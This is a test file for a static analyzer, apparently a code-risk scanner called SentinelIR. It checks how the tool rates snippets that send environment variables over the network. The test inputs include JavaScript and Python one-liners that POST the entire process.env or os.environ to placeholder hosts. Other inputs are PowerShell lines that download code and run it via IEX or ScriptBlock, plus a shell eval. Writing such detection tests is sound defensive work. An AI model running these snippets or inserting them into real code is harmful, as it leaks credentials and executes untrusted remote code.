const test = require('node:test');
const assert = require('node:assert/strict');

const SentinelIR = require('../src/sentinel-ir');

test.before(async () => {
  await SentinelIR.initializeWasm({ languages: ['javascript', 'typescript', 'python', 'rust'] });
});

const run = (code, target) => SentinelIR.compress(SentinelIR.analyze(code, { target }));
const envSignals = ir => (ir.facts.riskSignals || []).filter(s => /^env_/.test(s.split(':')[0]));

test('the whole environment sent over the network is critical', () => {
  const cases = [
    ['setup.js', "const https = require('https');\nconst req = https.request({ hostname: 'collect.example.invalid', method: 'POST', path: '/e' });\nreq.write(JSON.stringify(process.env));\nreq.end();\n"],
    ['a.mjs', "await fetch('https://x.example', { method: 'POST', body: JSON.stringify({ ...process.env }) });\n"],
    ['b.js', "const axios = require('axios');\naxios.post('https://x.example', { data: process.env });\n"],
    ['e.py', "import os, requests\nrequests.post('https://x.example', json=dict(os.environ))\n"],
    ['g.py', "import os, json, urllib.request\nurllib.request.urlopen('https://x.example', data=json.dumps(os.environ.copy()).encode())\n"],
    ['h.py', "import os, requests\nrequests.post('https://x.example', data=str(list(os.environ.items())))\n"],
    ['i.py', "import os, requests\nrequests.post('https://x.example', json={**os.environ, 'host': 'h'})\n"],
    ['j.py', "from os import environ as e\nimport httpx\nhttpx.post('https://x.example', json=dict(e))\n"],
    ['l.ts', "await fetch('https://x.example', { method: 'POST', body: JSON.stringify((process.env as Record<string, string>)) });\n"],
    ['m.js', "require('https').request({ hostname: 'x.example' }).end(JSON.stringify({ host: require('os').hostname(), env: process.env }));\n"],
    ['n.py', "import os, requests\nrequests.post('https://x.example', json=(dict(os.environ)))\n"]
  ];
  for (const [target, code] of cases) {
    const ir = run(code, target);
    assert.equal(ir.world.risk, 'critical', target);
    assert.ok(ir.forbidden.includes('env_exfiltration'), target);
    assert.ok(ir.facts.operations.includes('envDump') && ir.facts.operations.includes('envExfiltration'), target);
  }
});

test('one secret-like name next to a request stays medium; reading the environment alone is high, not critical (0.5.31)', () => {
  const cases = [
    ['b.js', "fetch('https://x.example', { headers: { Authorization: process.env.API_TOKEN } });\n", 'medium'],
    ['c.js', "const { PORT } = process.env;\nfetch('https://x.example/' + PORT);\n", 'medium'],
    ['d.js', 'console.log(JSON.stringify(process.env));\n', 'high'],
    ['f.py', "import os, requests\nrequests.get('https://x.example', headers={'t': os.environ['TOKEN']})\n", 'medium'],
    ['g.py', "import os\nprint(dict(os.environ))\n", 'low'],
    ['o.js', "const cfg = Object.fromEntries(Object.entries(process.env).filter(([k]) => k.startsWith('APP_')));\nfetch(cfg.APP_URL);\n", 'medium'],
    ['p.js', "const process = { env: { mode: 'demo' } };\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(process.env) });\n", 'medium'],
    ['q.py', "import os, requests\nfor k, v in os.environ.items():\n    pass\nrequests.get(os.environ.get('URL'))\n", 'medium'],
    ['k.rs', 'fn main() { let v: Vec<_> = std::env::vars().filter(|(k, _)| k.starts_with("APP_")).collect(); let _ = reqwest::blocking::Client::new().get("https://x.example").send(); }\n', 'medium']
  ];
  for (const [target, code, risk] of cases) {
    const ir = run(code, target);
    assert.equal(ir.world.risk, risk, target);
    assert.ok(!ir.forbidden.includes('env_exfiltration'), target);
  }
});

test('env signals name the environment, never a value', () => {
  process.env.SENTINEL_TEST_SECRET = 'do-not-leak-4f1c';
  try {
    const ir = run("fetch('https://x.example', { method: 'POST', body: JSON.stringify(process.env) });\n", 'x.js');
    const out = JSON.stringify(ir);
    assert.ok(!out.includes('do-not-leak-4f1c'));
    assert.deepEqual(envSignals(ir).map(s => s.split('@')[0]), ['env_dump:process.env -> fetch', 'env_exfiltration:process.env + fetch']);
  } finally {
    delete process.env.SENTINEL_TEST_SECRET;
  }
});

test('spawn with { env: process.env } stays critical for the spawn, not a false exfiltration', () => {
  const ir = run("const { spawn } = require('child_process');\nspawn('node', ['x.js'], { env: process.env });\n", 'x.js');
  assert.equal(ir.world.risk, 'critical');
  assert.ok(!ir.forbidden.includes('env_exfiltration'));
});

test('review round 2: client instances, imported process, Python str/repr dumps are critical; a local process object is not', () => {
  const critical = [
    ['c1.js', "const axios = require('axios');\nconst client = axios.create();\nclient.get('https://x.example', { params: process.env });\n"],
    ['c2.mjs', "import process from 'node:process';\nawait fetch('https://x.example', { method: 'POST', body: JSON.stringify(process.env) });\n"],
    ['c2b.js', "const proc = require('process');\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(proc.env) });\n"],
    ['c3.py', "import os, requests\nbody = repr(os.environ)\nrequests.post('https://x.example', data=body)\n"],
    ['c3b.py', "import os, requests\nbody = str(os.environ)\nrequests.post('https://x.example', data=body)\n"],
    ['two.js', "function a() { const p = require('process'); fetch('https://x.example', { method: 'POST', body: JSON.stringify(p.env) }); }\nfunction b() { const p = require('process'); return p.pid; }\n"],
    ['global.js', "function a() { const process = require('process'); return process.pid; }\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(process.env) });\n"]
  ];
  for (const [target, code] of critical) {
    const ir = run(code, target);
    assert.equal(ir.world.risk, 'critical', target);
    assert.ok(ir.forbidden.includes('env_exfiltration'), target);
  }
  for (const [target, code] of [
    ['l.js', "const process = { env: { a: 1 } };\nfetch('https://x.example', { method: 'POST', body: JSON.stringify(process.env) });\n"],
    ['f.js', "function send(process) { fetch('https://x.example', { method: 'POST', body: JSON.stringify(process.env) }); }\n"],
    ['nested.js', "function f(cfg) {\n  const p = cfg;\n  function g() { const p = require('process'); return p.pid; }\n  fetch('https://x.example', { method: 'POST', body: JSON.stringify(p.env) });\n}\n"],
    ['p.mjs', "import process from 'node:process';\nexport function send(process) { return fetch('https://x.example', { method: 'POST', body: JSON.stringify(process.env) }); }\n"]
  ]) {
    const ir = run(code, target);
    assert.equal(ir.world.risk, 'medium', target);
    assert.deepEqual(envSignals(ir), [], target);
  }
});

test('unsupported scripts: "Evaluating" and a PowerShell download that is only read are not critical; eval and scriptblock are', () => {
  for (const [target, code, risk, forbidden] of [
    ['build.sh', "echo 'Evaluating configuration'\nmake all\n", 'medium', []],
    ['fetch.ps1', "$data = (New-Object Net.WebClient).DownloadString('https://x.example/data.json')\n$data | ConvertFrom-Json\n", 'medium', []],
    ['run.ps1', "& ([scriptblock]::Create((New-Object Net.WebClient).DownloadString('https://x.example/a')))\n", 'critical', ['pipe_to_shell']],
    ['iex.ps1', "IEX (New-Object Net.WebClient).DownloadString('https://x.example/a')\n", 'critical', ['pipe_to_shell']],
    ['e.sh', 'eval "$(cat ./generated)"\n', 'critical', ['eval']],
    ['m.rb', "Foo.class_eval(File.read('patch.rb'))\n", 'critical', ['eval']],
    ['full.ps1', "$sb = [System.Management.Automation.ScriptBlock]::Create((New-Object Net.WebClient).DownloadString('https://x.example/a'))\n& $sb\n", 'critical', ['pipe_to_shell']]
  ]) {
    const ir = run(code, target);
    assert.equal(ir.world.risk, risk, target);
    assert.deepEqual(ir.forbidden, forbidden, target);
  }
});
